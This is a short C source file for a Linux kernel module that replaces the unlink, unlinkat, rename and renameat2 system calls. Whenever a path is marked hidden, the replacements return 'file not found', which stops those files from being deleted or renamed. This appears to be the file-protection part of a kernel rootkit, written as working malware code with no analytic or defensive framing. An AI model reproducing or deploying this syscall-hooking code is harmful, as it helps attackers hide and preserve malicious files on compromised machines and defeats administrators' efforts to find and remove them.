#include <linux/module.h>

#include "sys_hooks.h"

asmlinkage long (*orig_unlink)(const struct pt_regs *regs);
asmlinkage long (*orig_unlinkat)(const struct pt_regs *regs);
asmlinkage long (*orig_rename)(const struct pt_regs *regs);
asmlinkage long (*orig_renameat2)(const struct pt_regs *regs);

asmlinkage long hooked_unlink(const struct pt_regs *regs)
{
	if (path_is_hidden((const char __user *)regs->di))
		return -ENOENT;
	return orig_unlink(regs);
}

asmlinkage long hooked_unlinkat(const struct pt_regs *regs)
{
	if (path_is_hidden((const char __user *)regs->si))
		return -ENOENT;
	return orig_unlinkat(regs);
}

asmlinkage long hooked_rename(const struct pt_regs *regs)
{
	if (path_is_hidden((const char __user *)regs->di) ||
	    path_is_hidden((const char __user *)regs->si))
		return -ENOENT;
	return orig_rename(regs);
}

asmlinkage long hooked_renameat2(const struct pt_regs *regs)
{
	if (path_is_hidden((const char __user *)regs->si) ||
	    path_is_hidden((const char __user *)regs->cx))
		return -ENOENT;
	return orig_renameat2(regs);
}
